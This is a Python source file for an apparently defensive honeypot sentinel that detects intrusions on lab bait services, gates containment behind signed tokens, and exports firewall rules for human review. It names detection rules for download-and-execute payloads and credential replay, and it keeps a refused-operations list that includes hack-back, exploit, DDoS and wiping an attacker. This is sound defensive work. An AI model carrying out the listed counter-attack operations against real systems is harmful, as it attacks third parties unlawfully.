#!/usr/bin/env python3
"""Cerberus Sentinel: real-time detect -> mirror-isolate -> contain -> seal & refer. DEFENSIVE ONLY.

Credit: Christian Wilford (s3v3n), Founder, Singular/ty Defense Solutions, LLC. USER-ORIGINATED ask
(2026-11-23, t971u/t972u); CO-DESIGNED + IMPLEMENTED by Grok Bot. Docs: docs/offsec/CERBERUS_SENTINEL.md.

Pipeline (all on our own kit):
  StreamDetector   taps honeypot.SessionLog events live (listener hook), runs the DPI signatures on each
                   session's reassembled bytes + streaming port-scan + CERB-LEAK (a scoped lab credential
                   replayed at the bait; only its sha256 fingerprint is ever logged). Writes alerts.jsonl
                   and a Heimdall feed (both hash-chained JSONL).
  ContainmentGate  every mutation needs: lab target (loopback inside the isolated netns, or a lab vault) +
                   engagement ladder (stage1 switch, active in-window scope, target in scope) + a strict
                   AXA1 token (Ed25519, signed by AXIOS or HEIMDALL, bound to op/target/scope, unexpired,
                   single-use). No token -> detect + record + dry-run plan, nothing mutates.
                   Hack-back / counter-attack / any external target is refused and the refusal is ledgered.
  Enforcer         kernel nftables inside the lab netns when it works (redirect to mirror pen, reject with
                   tcp reset, rollback by exact rule handle); else userspace (honeypot steer / RST-on-accept).
                   Host-stack rules are never applied: they are EXPORTED as host-remediation.{nft,iptables}.
  Actions          isolate_source, kill_session (TCP RST), block_source, rotate_credential; every one has
                   rollback(action_id). All recorded in containment-ledger.jsonl (hash chain).

What it never does (enforced by NoOutboundInvariant in test_honeypot_dpi.py): open a connection to, scan,
resolve or touch an attacker / third party. 18 U.S.C. § 1030 (CFAA) has no self-defense exception; the
Aug 2026 presidential memo covers only vetted, DOJ/DHS-supervised programs, not this tool.

Maturity: BUILT + TESTED in an isolated user+net namespace. Host-network deployment: DESIGNED (exported rules).
Provenance: CO-DESIGNED (S3v3n spec) / IMPLEMENTED (assistant) / TESTED (test_cerberus_sentinel.py).
"""
from __future__ import annotations

import argparse
import asyncio
import base64
import hashlib
import hmac
import ipaddress
import json
import os
import re
import secrets
import shutil
import subprocess
import sys
import tempfile
import time
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Callable, Optional

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))

import dpi  # noqa: E402
import honeypot  # noqa: E402
import ladder  # noqa: E402

try:  # strict AXA1 attestation lives with the truth-lens glyph layer
    sys.path.append(str(HERE.parent / "truth-lens"))   # appended: offsec-lab modules (evidence.py) must win
    import glyph_private as GP  # noqa: E402
except Exception as _e:  # noqa: BLE001 - fail closed: no verifier means no mutation, ever
    GP = None
    GP_IMPORT_ERROR = repr(_e)[:200]
else:
    GP_IMPORT_ERROR = None

VERSION = "cerberus-sentinel 0.2.0"
CAPABILITY = "offsec.cerberus"
SIGNERS = {"AXIOS", "HEIMDALL"}
CONTAIN_OPS = {"isolate_source", "kill_session", "block_source", "rotate_credential", "rollback"}
HACKBACK_OPS = {"hack_back", "counter_attack", "strike", "exploit", "scan_source", "trace_source",
                "connect_back", "ddos", "takedown", "wipe_attacker"}
MIRROR_OFFSET = 20000
NFT_TABLE = "cerberus"
CFAA_NOTE = ("refused: Cerberus acts only on our own lab systems. Accessing or attacking someone else's computer "
             "('hack-back') is a federal crime under 18 U.S.C. § 1030 with no self-defense exception; "
             "refer to FBI/IC3 or CISA with the evidence packet instead.")


def _iso(ts: float | None = None) -> str:
    return datetime.fromtimestamp(time.time() if ts is None else ts, timezone.utc).isoformat(timespec="milliseconds")


def canon(obj) -> str:
    return json.dumps(obj, sort_keys=True, separators=(",", ":"), ensure_ascii=False, default=str)


def fingerprint(token: str) -> str:
    return hashlib.sha256(token.encode()).hexdigest()[:16]


# ============================================================================ hash-chained JSONL (CJL1)
class ChainedLog:
    """One JSON object per line: {"v":1,"prevHash","hash","body"} with hash = sha256(prevHash + body) and
    body the canonical JSON text of the entry. Storing body as text makes verification byte-exact in any
    language (lib/offsec/cerberus/store.ts verifies the same files without re-serialising)."""

    def __init__(self, path: str | Path):
        self.path = Path(path)
        self.path.parent.mkdir(parents=True, exist_ok=True)
        self.prev, self.n = "genesis", 0
        if self.path.exists():
            lines = [l for l in self.path.read_text("utf8").splitlines() if l.strip()]
            if lines:
                self.prev, self.n = json.loads(lines[-1])["hash"], len(lines)

    def append(self, kind: str, **fields) -> dict:
        body = {"seq": self.n + 1, "ts": _iso(), "kind": kind, **fields}
        text = canon(body)
        h = hashlib.sha256((self.prev + text).encode("utf8")).hexdigest()
        with open(self.path, "a", encoding="utf8") as fh:
            fh.write(json.dumps({"v": 1, "prevHash": self.prev, "hash": h, "body": text}, separators=(",", ":"),
                                ensure_ascii=False) + "\n")
        self.prev, self.n = h, self.n + 1
        return body

    @staticmethod
    def verify(path: str | Path) -> dict:
        p = Path(path)
        if not p.exists():
            return {"ok": True, "entries": 0, "problems": [], "head": "genesis"}
        prev, problems, n = "genesis", [], 0
        for n, line in enumerate((l for l in p.read_text("utf8").splitlines() if l.strip()), 1):
            try:
                e = json.loads(line)
            except ValueError:
                problems.append(f"entry {n}: not JSON")
                break
            if e.get("prevHash") != prev:
                problems.append(f"entry {n}: prevHash break")
                break
            if hashlib.sha256((prev + e.get("body", "")).encode("utf8")).hexdigest() != e.get("hash"):
                problems.append(f"entry {n}: hash mismatch (tampered)")
                break
            prev = e["hash"]
        return {"ok": not problems, "entries": n, "problems": problems, "head": prev}

    @staticmethod
    def bodies(path: str | Path) -> list[dict]:
        p = Path(path)
        if not p.exists():
            return []
        return [json.loads(json.loads(l)["body"]) for l in p.read_text("utf8").splitlines() if l.strip()]


# ============================================================================ scoped lab credential
class CredentialVault:
    """A lab-scoped bearer credential. The raw token lives only in memory; disk + ledger see fingerprints."""

    def __init__(self, name: str = "lab-api"):
        self.name = name
        self._active = secrets.token_urlsafe(32)
        self._stack: list[str] = []          # previous tokens, memory only, for rollback
        self.revoked: dict[str, str] = {}    # fingerprint -> revoked-at

    @property
    def target(self) -> str:
        return f"lab-vault:{self.name}"

    def current(self) -> str:
        return self._active

    def check(self, token: str) -> bool:
        return hmac.compare_digest((token or "").encode(), self._active.encode())

    def known(self) -> dict[str, str]:
        out = {fp: "revoked" for fp in self.revoked}
        out[fingerprint(self._active)] = "active"
        return out

    def rotate(self) -> dict:
        old = self._active
        self._stack.append(old)
        self._active = secrets.token_urlsafe(32)
        self.revoked[fingerprint(old)] = _iso()
        return {"vault": self.name, "revoked_fp": fingerprint(old), "active_fp": fingerprint(self._active),
                "generator": "secrets.token_urlsafe(32)"}

    def rollback(self) -> dict:
        if not self._stack:
            return {"vault": self.name, "rolled_back": False, "reason": "nothing to roll back"}
        cur = self._active
        self._active = self._stack.pop()
        self.revoked.pop(fingerprint(self._active), None)
        self.revoked[fingerprint(cur)] = _iso()
        return {"vault": self.name, "rolled_back": True, "restored_fp": fingerprint(self._active),
                "revoked_fp": fingerprint(cur)}


class ProtectedLabService:
    """Minimal HTTP resource inside the lab netns that only answers with the vault's active token (else 401).
    Serves inbound requests only; it is the thing a rotation must provably lock the stolen token out of."""

    def __init__(self, vault: CredentialVault, port: int, host: str = "127.0.0.1", isolated: bool | None = None):
        self.vault, self.port, self.host, self.isolated = vault, port, host, isolated
        self.access: list[dict] = []
        self._srv = None

    async def start(self):
        ok, why = honeypot.bind_allowed(self.host, self.port, self.isolated)
        if not ok:
            raise PermissionError(f"refusing to bind protected lab service {self.host}:{self.port}: {why}")
        self._srv = await asyncio.start_server(self._handle, self.host, self.port)
        return self

    async def stop(self):
        if self._srv:
            self._srv.close()
            await self._srv.wait_closed()

    async def _handle(self, r: asyncio.StreamReader, w: asyncio.StreamWriter):
        try:
            raw = await asyncio.wait_for(r.read(8192), 3)
        except (asyncio.TimeoutError, ConnectionError):
            raw = b""
        m = re.search(rb"\r\nAuthorization: Bearer ([^\r\n]+)", raw, re.I)
        tok = m.group(1).decode("latin1").strip() if m else ""
        ok = bool(tok) and self.vault.check(tok)
        self.access.append({"ts": _iso(), "fp": fingerprint(tok) if tok else None, "status": 200 if ok else 401})
        body = b'{"ok":true,"resource":"lab-protected"}' if ok else b'{"ok":false,"error":"unauthorized"}'
        status = b"200 OK" if ok else b"401 Unauthorized"
        w.write(b"HTTP/1.1 " + status + b"\r\nContent-Type: application/json\r\nContent-Length: " +
                str(len(body)).encode() + b"\r\nConnection: close\r\n\r\n" + body)
        try:
            await w.drain()
            w.close()
            await w.wait_closed()
        except ConnectionError:
            pass


# ============================================================================ enforcement backends
def _nft_bin() -> Optional[str]:
    return shutil.which("nft") or next((p for p in ("/usr/sbin/nft", "/sbin/nft") if os.path.exists(p)), None)


class Enforcer:
    """Kernel nftables inside the lab netns if available, otherwise userspace gates on the honeypot.

    Kernel mode is only ever used when honeypot.in_isolated_netns() is true: this class will not add a rule to
    a host network stack. For the host, export_host_remediation() writes reviewable scripts instead."""

    HANDLE_RE = re.compile(r"# handle (\d+)")

    def __init__(self, hp: "honeypot.Honeypot", mode: str = "auto"):
        self.hp, self.requested = hp, mode
        self.mode, self.probe_detail = "userspace", {}
        self.nft = _nft_bin()
        self.applied: list[dict] = []   # every rule ever applied (for export + evidence)

    def _run(self, *args: str) -> tuple[int, str]:
        r = subprocess.run([self.nft, *args], capture_output=True, text=True, timeout=10)
        return r.returncode, (r.stdout + r.stderr).strip()

    def probe(self) -> dict:
        d = {"requested": self.requested, "nft": self.nft, "isolated_netns": honeypot.in_isolated_netns()}
        if self.requested in ("auto", "kernel") and self.nft and d["isolated_netns"]:
            steps = [("add", "table", "inet", NFT_TABLE),
                     ("add", "chain", "inet", NFT_TABLE, "nat_out", "{ type nat hook output priority -100; }"),
                     ("add", "chain", "inet", NFT_TABLE, "filt_in", "{ type filter hook input priority 0; }")]
            for s in steps:
                rc, out = self._run(*s)
                if rc != 0:
                    d["kernel_error"] = f"{' '.join(s[:4])}: {out[:200]}"
                    break
            else:
                self.mode = "kernel-nft"
        elif self.requested == "kernel":
            d["kernel_error"] = "kernel mode needs nft + an isolated lab netns (never the host stack)"
        if self.requested == "kernel" and self.mode != "kernel-nft":
            raise RuntimeError(f"kernel enforcement unavailable: {d.get('kernel_error')}")
        d["mode"] = self.mode
        self.probe_detail = d
        return d

    def _add(self, chain: str, rule: list[str]) -> int:
        rc, out = self._run("-e", "-a", "add", "rule", "inet", NFT_TABLE, chain, *rule)
        m = self.HANDLE_RE.search(out)
        if rc != 0 or not m:
            raise RuntimeError(f"nft add rule failed: {out[:300]}")
        return int(m.group(1))

    def redirect(self, src: str, port_map: dict[int, int]) -> dict:
        """New connections from src to each bait port land on its mirror pen instead."""
        if self.mode == "kernel-nft":
            handles = [self._add("nat_out", ["ip", "saddr", src, "tcp", "dport", str(p), "redirect", "to", f":{m}"])
                       for p, m in sorted(port_map.items())]
            info = {"backend": "kernel-nft", "chain": "nat_out", "handles": handles}
        else:
            self.hp.steer.add(src)
            info = {"backend": "userspace", "gate": "honeypot.steer", "src": src}
        info["rid"] = uuid.uuid4().hex[:8]
        self.applied.append({"type": "redirect", "src": src, "ports": port_map, **info})
        return info

    def reject(self, src: str) -> dict:
        """New TCP connections from src are refused (RST)."""
        if self.mode == "kernel-nft":
            h = self._add("filt_in", ["ip", "saddr", src, "meta", "l4proto", "tcp", "reject", "with", "tcp", "reset"])
            info = {"backend": "kernel-nft", "chain": "filt_in", "handles": [h]}
        else:
            self.hp.blocklist.add(src)
            info = {"backend": "userspace", "gate": "honeypot.blocklist (RST on accept)", "src": src}
        info["rid"] = uuid.uuid4().hex[:8]
        self.applied.append({"type": "reject", "src": src, **info})
        return info

    def undo(self, info: dict) -> dict:
        for a in self.applied:   # exports reflect live state: a rolled-back rule is not re-exported
            if a.get("rid") == info.get("rid"):
                a["rolled_back"] = True
        if info.get("backend") == "kernel-nft":
            deleted = []
            for h in info["handles"]:
                rc, out = self._run("delete", "rule", "inet", NFT_TABLE, info["chain"], "handle", str(h))
                if rc != 0:
                    raise RuntimeError(f"nft delete handle {h} failed: {out[:200]}")
                deleted.append(h)
            still = [h for h in deleted if f"# handle {h}\n" in self.ruleset() + "\n"]
            return {"backend": "kernel-nft", "deleted_handles": deleted, "verified_absent": not still}
        gate = self.hp.steer if "steer" in info.get("gate", "") else self.hp.blocklist
        gate.discard(info["src"])
        return {"backend": "userspace", "removed": info["src"], "verified_absent": info["src"] not in gate}

    def ruleset(self) -> str:
        if self.mode != "kernel-nft":
            return f"# userspace enforcement\nsteer={sorted(self.hp.steer)}\nblocklist={sorted(self.hp.blocklist)}\n"
        rc, out = self._run("-a", "list", "table", "inet", NFT_TABLE)
        return out if rc == 0 else f"# list failed: {out}"

    def teardown(self):
        if self.mode == "kernel-nft":
            self._run("delete", "table", "inet", NFT_TABLE)


def export_host_remediation(applied: list[dict], out_dir: Path, check_with_nft: bool = True) -> dict:
    """Write host-remediation.nft + host-remediation.iptables from what Cerberus applied in the lab.
    EXPORTED, NOT APPLIED: a human reviews and runs them on a host they own. Optional `nft -c` syntax check
    (check mode, no kernel change) is run when nft is available."""
    out_dir.mkdir(parents=True, exist_ok=True)
    nft_lines, ipt = [], []
    undone = [a for a in applied if a.get("rolled_back")]
    applied = [a for a in applied if not a.get("rolled_back")]
    for a in applied:
        if a["type"] == "redirect":
            for p, m in sorted(a["ports"].items()):
                nft_lines.append(f"    ip saddr {a['src']} tcp dport {p} redirect to :{m}")
                ipt.append(f"iptables -t nat -A PREROUTING -s {a['src']} -p tcp --dport {p} -j REDIRECT --to-ports {m}")
        elif a["type"] == "reject":
            ipt.append(f"iptables -A INPUT -s {a['src']} -p tcp -j REJECT --reject-with tcp-reset")
    rejects = [f"    ip saddr {a['src']} meta l4proto tcp reject with tcp reset" for a in applied if a["type"] == "reject"]
    head = ("# Cerberus Sentinel host remediation -- EXPORTED, NOT APPLIED.\n"
            "# Generated from containment actions taken inside the isolated lab netns. Review every line,\n"
            "# confirm the sources are attackers hitting YOUR host, then apply on that host only.\n"
            "# Defensive filtering of your own traffic only; nothing here reaches out to the source.\n" +
            "".join(f"# rolled back in lab (not exported): {a['type']} {a['src']}\n" for a in undone))
    nft_txt = (f"#!/usr/sbin/nft -f\n{head}table inet cerberus_host {{\n"
               f"  chain prerouting {{\n    type nat hook prerouting priority -100;\n" + "\n".join(nft_lines) +
               "\n  }\n  chain input {\n    type filter hook input priority 0;\n" + "\n".join(rejects) + "\n  }\n}\n")
    ipt_txt = "#!/bin/sh\n" + head + "set -eu\n" + "\n".join(ipt) + "\n"
    (out_dir / "host-remediation.nft").write_text(nft_txt, "utf8")
    (out_dir / "host-remediation.iptables").write_text(ipt_txt, "utf8")
    res = {"nft": str(out_dir / "host-remediation.nft"), "iptables": str(out_dir / "host-remediation.iptables"),
           "rules": len(ipt), "rolled_back_not_exported": len(undone), "applied_to_host": False, "nft_check": "not run"}
    nft = _nft_bin()
    if check_with_nft and nft and honeypot.in_isolated_netns():
        r = subprocess.run([nft, "-c", "-f", str(out_dir / "host-remediation.nft")], capture_output=True, text=True, timeout=10)
        res["nft_check"] = "ok (nft -c, syntax/semantics only)" if r.returncode == 0 else f"failed: {(r.stderr or r.stdout)[:200]}"
    return res


# ============================================================================ containment gate
def lab_target(target: str) -> tuple[bool, str]:
    """Containment targets are our own lab: a loopback source address inside the isolated netns, or a lab
    vault. Anything else (a public IP, a hostname, a private host we don't run) is not ours to touch."""
    if target.startswith("lab-vault:") and len(target) > 10:
        return True, "lab vault"
    try:
        ip = ipaddress.ip_address(target)
    except ValueError:
        return False, f"{target!r} is not a lab address or lab vault"
    if not ip.is_loopback:
        return False, f"{target} is outside the lab (only loopback sources inside the isolated netns are contained)"
    return True, "lab loopback"


class ContainmentGate:
    def __init__(self, *, ledger: ChainedLog, scope_id: str | None, ring=None, root=None, operator: str = "cerberus",
                 stage1_enabled: bool | None = None):
        self.ledger, self.scope_id, self.ring, self.root = ledger, scope_id, ring, root
        self.operator, self.stage1_enabled = operator, stage1_enabled
        self.seen_nonces: set = set()

    def _refuse(self, op, target, reason, kind="refused", **extra) -> dict:
        d = {"allowed": False, "op": op, "target": target, "reason": reason, "decision": kind, **extra}
        self.ledger.append("gate", **d)
        return d

    def authorize(self, op: str, target: str, token: Optional[str], now: float | None = None) -> dict:
        if op in HACKBACK_OPS or op not in CONTAIN_OPS:
            return self._refuse(op, target, CFAA_NOTE, kind="hack_back_refused")
        ok, why = lab_target(target)
        if not ok:
            return self._refuse(op, target, f"out_of_lab_target: {why}. Host/external containment is EXPORTED as "
                                "host-remediation rules for a human to apply on their own host; " + CFAA_NOTE,
                                kind="out_of_scope_refused")
        if not token:
            return self._refuse(op, target, "no AXA1 token: detect + record only (dry-run plan logged)", kind="dry_run")
        if GP is None:
            return self._refuse(op, target, f"AXA1 verifier unavailable (fail closed): {GP_IMPORT_ERROR}")
        if self.ring is None:
            return self._refuse(op, target, "no verifier keyring loaded (fail closed)")
        v = GP.verify_attestation(token, self.ring, f"cerberus.{op}", target, self.scope_id or "", now=now,
                                  seen_nonces=self.seen_nonces)
        claims = v.get("claims") or {}
        if not v["ok"]:
            return self._refuse(op, target, f"AXA1 rejected: {v['reason']}", signer=claims.get("by"))
        if claims.get("by") not in SIGNERS:
            return self._refuse(op, target, f"AXA1 signer {claims.get('by')!r} is not AXIOS/HEIMDALL", signer=claims.get("by"))
        lt = target if not target.startswith("lab-vault:") else "lab-netns"
        lc = ladder.enforce(capability=f"{CAPABILITY}.{op}", scope_id=self.scope_id, target=lt,
                            attestation=f"authorized under scope {self.scope_id} via AXA1 nonce {claims.get('nonce')}",
                            operator=self.operator, stage1_enabled=self.stage1_enabled, root=self.root)
        if not lc.allowed:
            return self._refuse(op, target, f"ladder stage {lc.stage}: {lc.reason}", signer=claims.get("by"))
        d = {"allowed": True, "op": op, "target": target, "reason": "ok", "decision": "allowed",
             "signer": claims["by"], "nonce": claims.get("nonce"), "token_exp": claims.get("exp")}
        self.ledger.append("gate", **d)
        return d


class PriestAuthorizer:
    """Signs a fresh single-use AXA1 token per containment op. Holder = AXIOS/HEIMDALL agent with the priest
    key; this is the accountable decision point. policy limits which ops it will ever sign."""

    def __init__(self, ring, ops: set[str] | None = None, ttl_s: int = 120):
        self.ring, self.ops, self.ttl_s = ring, ops or (CONTAIN_OPS - set()), ttl_s

    def __call__(self, op: str, target: str, scope_id: str) -> Optional[str]:
        if op not in self.ops:
            return None
        return GP.attest(self.ring, f"cerberus.{op}", target, scope_id, ttl_s=self.ttl_s)


def keyrings(master: bytes | None = None):
    """(signer ring for HEIMDALL, verify-only ring for CERBERUS). Master from glyph_private.load_master()
    (AXIOGLYPH_MASTER_KEY / key file outside git) unless an ephemeral one is passed (selftest)."""
    if GP is None:
        raise RuntimeError(f"glyph_private unavailable: {GP_IMPORT_ERROR}")
    master = master if master is not None else GP.load_master()
    if master is None:
        return None, None
    gate = GP.PriestGate(master, roster={**GP.DEFAULT_ROSTER, "CERBERUS": "initiate"})
    return gate.issue("HEIMDALL"), gate.issue("CERBERUS")


# ============================================================================ streaming detection
TOKEN_CAND = re.compile(rb"[A-Za-z0-9_\-]{32,64}")
STREAM_RULES = [  # (rule, title, severity, ATT&CK, regex) -- the same signatures dpi.py runs on pcaps
    ("DPI-003", "Docker Engine API abuse attempt (container create/exec)", "high",
     "T1610 Deploy Container / T1609 Container Administration Command", dpi.DOCKER_ABUSE),
    ("DPI-004", "Download-and-execute payload", "high", "T1105 Ingress Tool Transfer", dpi.DOWNLOAD_EXEC),
    ("DPI-006", "Exploit / injection string", "high", "T1190 Exploit Public-Facing Application", dpi.EXPLOIT_STR),
    ("DPI-007", "Crypto-miner indicator", "high", "T1496 Resource Hijacking", dpi.MINER),
    ("DPI-002", "Scanner / automation tool fingerprint", "low", "T1595 Active Scanning", dpi.SCANNER_UA),
]


class StreamDetector:
    def __init__(self, alerts: ChainedLog, feed: Optional[ChainedLog] = None, vaults: list[CredentialVault] | None = None,
                 on_alert: Optional[Callable[[dict], None]] = None, portscan_ports: int = dpi.PORTSCAN_DISTINCT_PORTS):
        self.alerts, self.feed, self.vaults, self.on_alert = alerts, feed, vaults or [], on_alert
        self.portscan_ports = portscan_ports
        self.sessions: dict[str, dict] = {}
        self.ports_by_src: dict[str, set] = {}
        self.fired: set = set()
        self.raised: list[dict] = []

    def _raise(self, rule, title, sev, attack, sess: dict, evidence: str, **extra):
        key = (sess.get("sid"), rule) if rule != "DPI-001" else (sess["src_ip"], rule)
        if key in self.fired:
            return
        self.fired.add(key)
        a = {"alert_id": f"CA-{uuid.uuid4().hex[:10]}", "t_detect": time.time(), "rule": rule, "title": title,
             "severity": sev, "attack": attack, "sid": sess.get("sid"), "src_ip": sess["src_ip"],
             "dst_port": sess.get("dst_port"), "service": sess.get("service"), "role": sess.get("role"),
             "evidence": dpi.defang(evidence)[:200], **extra}
        self.alerts.append("alert", **a)
        if self.feed is not None:
            self.feed.append("heimdall_alert", source="cerberus-sentinel", severity=sev, rule=rule, attack=attack,
                             message=f"{title} from {a['src_ip']} -> :{a['dst_port']}", alert_id=a["alert_id"],
                             src_ip=a["src_ip"])
        self.raised.append(a)
        if self.on_alert:
            self.on_alert(a)

    def feed_event(self, ev: dict):
        kind = ev.get("event")
        sid = ev.get("sid")
        if kind == "open":
            s = {"sid": sid, "src_ip": ev["src_ip"], "dst_port": ev["dst_port"], "service": ev.get("service"),
                 "role": ev.get("role", "bait"), "buf": b""}
            self.sessions[sid] = s
            if s["role"] == "bait":
                ports = self.ports_by_src.setdefault(s["src_ip"], set())
                ports.add(s["dst_port"])
                if len(ports) >= self.portscan_ports:
                    self._raise("DPI-001", "Port scan (connections to many distinct bait ports)", "medium",
                                "T1046 Network Service Discovery", s, ",".join(map(str, sorted(ports))))
        elif kind == "recv" and sid in self.sessions:
            s = self.sessions[sid]
            s["buf"] = (s["buf"] + base64.b64decode(ev.get("b64", "")))[-65536:]
            for rule, title, sev, attack, rx in STREAM_RULES:
                m = rx.search(s["buf"])
                if m:
                    self._raise(rule, title, sev, attack, s, m.group(0).decode("latin1"))
            for m in TOKEN_CAND.finditer(s["buf"]):
                fp = fingerprint(m.group(0).decode("latin1"))
                for v in self.vaults:
                    status = v.known().get(fp)
                    if status:
                        self._raise("CERB-LEAK", "Scoped lab credential replayed at bait", "high",
                                    "T1078 Valid Accounts / T1552 Unsecured Credentials", s,
                                    f"credential fingerprint {fp} ({status}); raw token redacted",
                                    vault=v.name, credential_fp=fp, credential_status=status)
        elif kind == "cred_attempt" and sid in self.sessions:
            self._raise("DPI-005", "Credential attempt", "medium", "T1110 Brute Force", self.sessions[sid],
                        f"{ev.get('service')} user={ev.get('user', '')[:32]} password_sha256={ev.get('password_sha256', '')[:12]}...")
        elif kind == "close":
            self.sessions.pop(sid, None)


# ============================================================================ sentinel core
RESPONSE_POLICY = {
    "CERB-LEAK": ["kill_session", "rotate_credential", "block_source"],
    "high": ["kill_session", "isolate_source"],
    "medium": ["isolate_source"],
    "low": [],
    "info": [],
}


class Sentinel:
    """Wires detector -> gate -> enforcer/actions on the honeypot's event loop. Construct, then await start()."""

    def __init__(self, hp: "honeypot.Honeypot", run_dir: str | Path, *, scope_id: str | None, verifier_ring=None,
                 authorizer: Optional[Callable[[str, str, str], Optional[str]]] = None, root=None,
                 vaults: list[CredentialVault] | None = None, enforce_mode: str = "auto", operator: str = "cerberus",
                 stage1_enabled: bool | None = None, policy: dict | None = None):
        self.hp, self.run_dir = hp, Path(run_dir)
        self.run_dir.mkdir(parents=True, exist_ok=True)
        self.ledger = ChainedLog(self.run_dir / "containment-ledger.jsonl")
        self.alerts_log = ChainedLog(self.run_dir / "alerts.jsonl")
        self.feed = ChainedLog(self.run_dir / "heimdall-feed.jsonl")
        self.scope_id, self.authorizer, self.operator = scope_id, authorizer, operator
        self.vaults = {v.target: v for v in (vaults or [])}
        self.gate = ContainmentGate(ledger=self.ledger, scope_id=scope_id, ring=verifier_ring, root=root,
                                    operator=operator, stage1_enabled=stage1_enabled)
        self.enforcer = Enforcer(hp, enforce_mode)
        self.detector = StreamDetector(self.alerts_log, self.feed, list(self.vaults.values()), on_alert=self._on_alert)
        self.policy = policy or RESPONSE_POLICY
        self.actions: dict[str, dict] = {}
        self.isolated: dict[str, str] = {}   # src -> action_id
        self.blocked: dict[str, str] = {}
        self._q: asyncio.Queue | None = None
        self._task = None
        hp.on_event = self.detector.feed_event

    # -- lifecycle
    async def start(self) -> "Sentinel":
        self._q = asyncio.Queue()
        probe = self.enforcer.probe()
        self.ledger.append("start", version=VERSION, scope_id=self.scope_id, enforcement=probe,
                           verifier=bool(self.gate.ring), armed=self.authorizer is not None,
                           hack_back="permanently disabled (CFAA 18 U.S.C. § 1030)")
        self._task = asyncio.get_running_loop().create_task(self._responder())
        return self

    async def drain(self, settle: float = 0.15):
        await asyncio.sleep(settle)
        await self._q.join()

    async def stop(self):
        await self.drain(0.05)
        self._task.cancel()
        self.ledger.append("stop", actions=len(self.actions), alerts=len(self.detector.raised))

    def bait_ports(self) -> dict[int, int]:
        return {s.port: s.port + MIRROR_OFFSET for s in self.hp.services if s.role == "bait"}

    # -- detection -> response
    def _on_alert(self, a: dict):
        if self._q is not None:
            self._q.put_nowait(a)

    async def _responder(self):
        while True:
            a = await self._q.get()
            try:
                ops = self.policy.get(a["rule"]) or self.policy.get(a["severity"], [])
                for op in ops:
                    await self._respond(op, a)
            except Exception as e:  # noqa: BLE001 - a response failure is recorded, never silently dropped
                self.ledger.append("error", alert_id=a.get("alert_id"), error=repr(e)[:300])
            finally:
                self._q.task_done()

    async def _respond(self, op: str, a: dict):
        src = a["src_ip"]
        if op == "isolate_source" and (src in self.isolated or src in self.blocked):
            return
        if op == "block_source" and src in self.blocked:
            return
        if op == "kill_session":
            live = self.hp.live_sessions().get(a["sid"])
            if not live or live["role"] != "bait":
                self.ledger.append("skipped", op=op, alert_id=a["alert_id"], sid=a["sid"],
                                   reason="session already closed" if not live else "session is in the mirror pen")
                return
        if op == "rotate_credential":
            if not a.get("vault"):
                return
            target = f"lab-vault:{a['vault']}"
        else:
            target = src
        await self.contain(op, target, alert=a)

    def _token(self, op: str, target: str) -> Optional[str]:
        return self.authorizer(op, target, self.scope_id or "") if self.authorizer else None

    async def contain(self, op: str, target: str, *, alert: dict | None = None, token: str | None = None,
                      **params) -> dict:
        """Gate then execute one containment op. Returns the ledger record (executed or dry-run/refused)."""
        tok = token if token is not None else self._token(op, target)
        g = self.gate.authorize(op, target, tok)
        aid = f"ACT-{uuid.uuid4().hex[:10]}"
        base = {"action_id": aid, "op": op, "target": target, "alert_id": (alert or {}).get("alert_id"),
                "rule": (alert or {}).get("rule")}
        if not g["allowed"]:
            plan = {**base, "executed": False, "decision": g["decision"], "reason": g["reason"],
                    "plan": self._plan(op, target, alert)}
            self.ledger.append("planned" if g["decision"] == "dry_run" else "refused", **plan)
            return plan
        t0 = time.time()
        result = await self._execute(op, target, alert, params)
        rec = {**base, "executed": True, "signer": g["signer"], "result": result,
               "latency_ms_from_detect": round((t0 - alert["t_detect"]) * 1000, 2) if alert else None,
               "exec_ms": round((time.time() - t0) * 1000, 2), "backend": result.get("backend")}
        self.actions[aid] = {**rec, "rolled_back": False}
        self.ledger.append("action", **rec)
        self.feed.append("heimdall_containment", source="cerberus-sentinel", severity="info", op=op, target=target,
                         action_id=aid, message=f"{op} {target} ({result.get('backend', 'n/a')})")
        return rec

    def _plan(self, op, target, alert) -> str:
        return {"isolate_source": f"redirect {target} bait ports -> mirror pens (+{MIRROR_OFFSET})",
                "kill_session": f"TCP RST session {(alert or {}).get('sid')}",
                "block_source": f"reject new TCP from {target} (tcp reset)",
                "rotate_credential": f"rotate {target}, revoke the replayed token",
                "rollback": f"undo {target}"}.get(op, "none (refused op)")

    async def _execute(self, op: str, target: str, alert: dict | None, params: dict) -> dict:
        if op == "isolate_source":
            info = self.enforcer.redirect(target, self.bait_ports())
            self.isolated[target] = "pending"
            return {**info, "undo": info, "mirror_ports": self.bait_ports()}
        if op == "block_source":
            info = self.enforcer.reject(target)
            self.blocked[target] = "pending"
            return {**info, "undo": info}
        if op == "kill_session":
            sid = params.get("sid") or (alert or {}).get("sid")
            r = self.hp.kill_session(sid, reason=f"cerberus {(alert or {}).get('rule')}")
            return {**r, "backend": "socket (SO_LINGER=0 + abort -> RST)"}
        if op == "rotate_credential":
            v = self.vaults.get(target)
            if not v:
                raise KeyError(f"no lab vault {target}")
            return {**v.rotate(), "backend": "lab vault"}
        raise ValueError(op)

    async def rollback(self, action_id: str, token: str | None = None) -> dict:
        act = self.actions.get(action_id)
        if not act:
            return {"action_id": action_id, "rolled_back": False, "reason": "unknown action"}
        if act["rolled_back"]:
            return {"action_id": action_id, "rolled_back": False, "reason": "already rolled back"}
        tok = token if token is not None else self._token("rollback", act["target"])
        g = self.gate.authorize("rollback", act["target"], tok)
        if not g["allowed"]:
            rec = {"action_id": action_id, "rolled_back": False, "decision": g["decision"], "reason": g["reason"]}
            self.ledger.append("rollback_refused", **rec)
            return rec
        op, res = act["op"], act["result"]
        if op in ("isolate_source", "block_source"):
            undo = self.enforcer.undo(res["undo"])
            (self.isolated if op == "isolate_source" else self.blocked).pop(act["target"], None)
        elif op == "rotate_credential":
            undo = self.vaults[act["target"]].rollback()
        else:
            undo = {"note": "a TCP RST cannot be un-sent; nothing to roll back", "reversible": False}
        act["rolled_back"] = True
        rec = {"action_id": action_id, "op": op, "target": act["target"], "rolled_back": True, "undo": undo,
               "signer": g["signer"]}
        self.ledger.append("rollback", **rec)
        self.feed.append("heimdall_containment", source="cerberus-sentinel", severity="info", op="rollback",
                         target=act["target"], action_id=action_id, message=f"rollback {op} {act['target']}")
        return rec

    async def request(self, op: str, target: str, token: str | None = None) -> dict:
        """Operator entry point (e.g. from the hub or CLI). Hack-back ops land here and are refused."""
